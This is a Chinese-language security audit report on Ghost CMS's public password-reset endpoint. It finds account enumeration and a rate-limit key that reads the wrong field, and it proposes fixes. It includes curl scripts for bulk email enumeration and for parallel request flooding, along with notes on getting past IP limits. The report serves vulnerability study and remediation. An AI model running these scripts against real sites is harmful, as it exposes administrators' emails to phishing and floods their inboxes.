# 接口审计报告

## 1. 审计入口
- 审计函数：`api.authentication.generateResetToken`
- 路由/URL：`POST /ghost/api/admin/authentication/password_reset`
- 文件位置：`ghost/core/core/server/web/api/endpoints/admin/routes.js:282`
- 认证要求：公开接口，无后台认证

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `password_reset[0].email` | JSON Body | Email 字符串 | 是 | 经邮箱格式校验 |
| 速率限制键 | `req.body.username` | Body | 字符串 | 间接受控 | `userReset` 中间件读取的是 `username` 而不是 `email` |
| 请求源 | IP | 网络层 | IP | 间接受控 | `globalReset` 以 IP 为维度限速 |

## 3. 数据流分析

1. 路由在 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):282 注册为 `POST /ghost/api/admin/authentication/password_reset`。
2. 路由中间件链为：
   - `shared.middleware.brute.globalReset`
   - `shared.middleware.brute.userReset`
   - `http(api.authentication.generateResetToken)`
3. `globalReset` 和 `userReset` 实现在 [ghost/core/core/server/web/shared/middleware/brute.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/shared/middleware/brute.js)：
   - `globalReset` 以路径和 IP 维度限速。
   - `userReset` 的 key 是 ``${_req.body.username}reset``，它读取的是 `req.body.username`，不是该接口实际使用的 `password_reset[0].email`。
4. 输入校验位于 [ghost/core/core/server/api/endpoints/utils/validators/input/password_reset.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/utils/validators/input/password_reset.js):26 的 `generateResetToken()`：
   - 读取 `frame.data.password_reset?.[0]?.email`
   - 要求其为字符串且满足 `validator.isEmail`
5. 业务逻辑在 [ghost/core/core/server/api/endpoints/authentication.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/authentication.js):129 的 `generateResetToken`：
   - `auth.setup.assertSetupCompleted(true)()`
   - `auth.passwordreset.generateToken(email, api.settings)`
   - `auth.passwordreset.sendResetNotification(token, api.mail)`
6. `generateToken()` 在 [ghost/core/core/server/services/auth/passwordreset.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/auth/passwordreset.js):33：
   - 读取设置项 `db_hash`
   - `models.User.getByEmail(email)`
   - 若用户不存在，抛出 `NotFoundError('User not found.')`
   - 若存在，则用 `email + dbHash + password + expires` 生成重置 token
7. `sendResetNotification()` 在同文件第 148 行左右：
   - 构造后台 reset URL
   - 渲染邮件模板
   - 发送密码重置邮件
8. 敏感操作点：
   - 通过公开接口探测用户邮箱是否存在
   - 公开触发后台用户密码重置邮件
   - 对不存在/存在邮箱的处理路径不同

## 4. 漏洞列表

### 漏洞 1: 账户枚举
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  该接口对外公开，且在生成 reset token 时调用 `models.User.getByEmail(email)`。若用户不存在，会抛出 `User not found.` 类型错误；若存在，则继续发送邮件。只要响应体、状态码、错误消息、耗时或下游邮件副作用可区分，就可以枚举后台用户邮箱。
- 漏洞触发数据流：
  `POST /ghost/api/admin/authentication/password_reset`
  -> `validators.input.password_reset.generateResetToken`
  -> `api.authentication.generateResetToken`
  -> `auth.passwordreset.generateToken`
  -> `models.User.getByEmail(email)`
  -> 用户存在/不存在分支明显不同
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/authentication/password_reset HTTP/1.1
Host: target
Content-Type: application/json

{
  "password_reset": [{
    "email": "victim@example.com"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i 'https://target/ghost/api/admin/authentication/password_reset' \
  -H 'Content-Type: application/json' \
  -d '{"password_reset":[{"email":"victim@example.com"}]}'
```
批量枚举示例：
```bash
while read email; do
  curl -s 'https://target/ghost/api/admin/authentication/password_reset' \
    -H 'Content-Type: application/json' \
    -d "{\"password_reset\":[{\"email\":\"$email\"}]}" \
    -o /tmp/resp.txt -w "$email\t%{http_code}\n"
done < emails.txt
```
- 影响：
  攻击者可确定后台用户邮箱，为定向撞库、社工和钓鱼提供高价值情报。
- 利用前提：
  无需认证。
- 现有防护：
  IP 级别的 `globalReset` 限流；邮箱格式校验。
- 绕过/失败原因分析：
  分布式来源、低频枚举或代理池可弱化 IP 限流效果。

### 漏洞 2: 用户维度限速键与真实输入字段不一致
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  路由使用 `shared.middleware.brute.userReset` 试图按“同一用户”限速，但中间件实现读取的是 `req.body.username`，而此接口真实输入字段是 `password_reset[0].email`。结果是该用户维度限速在这个接口上基本不起作用，公开暴露面退化为仅靠 IP 维度限制。
- 漏洞触发数据流：
  `POST /ghost/api/admin/authentication/password_reset`
  -> `shared.middleware.brute.userReset`
  -> key = `${req.body.username}reset`
  -> 该字段为空或未设置
  -> 无法对目标邮箱建立稳定的用户级限速键
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/authentication/password_reset HTTP/1.1
Host: target
Content-Type: application/json

{
  "password_reset": [{
    "email": "victim@example.com"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
seq 1 20 | while read _; do
  curl -s 'https://target/ghost/api/admin/authentication/password_reset' \
    -H 'Content-Type: application/json' \
    -d '{"password_reset":[{"email":"victim@example.com"}]}' >/dev/null &
done
wait
```
- 影响：
  降低密码重置接口对单用户邮箱的保护强度，增加邮件轰炸和枚举成功率。
- 利用前提：
  无需认证。
- 现有防护：
  `globalReset` 仍会按 IP 生效。
- 绕过/失败原因分析：
  只要请求不提供 `username`，该用户维度限速基本无法绑定到目标邮箱。

## 5. 待验证点
- 实际错误响应是否直接暴露 `User not found.` 或其他可区分字段。
- `api-framework` 是否对 `NotFoundError` 做统一模糊化处理。
- 上游是否存在单独的网关限流。

## 6. 结论
该接口最主要的问题是公开邮箱枚举，以及用户维度限速实现与真实输入字段不匹配。建议优先修复 `userReset` 键来源，并对存在/不存在邮箱返回统一响应。
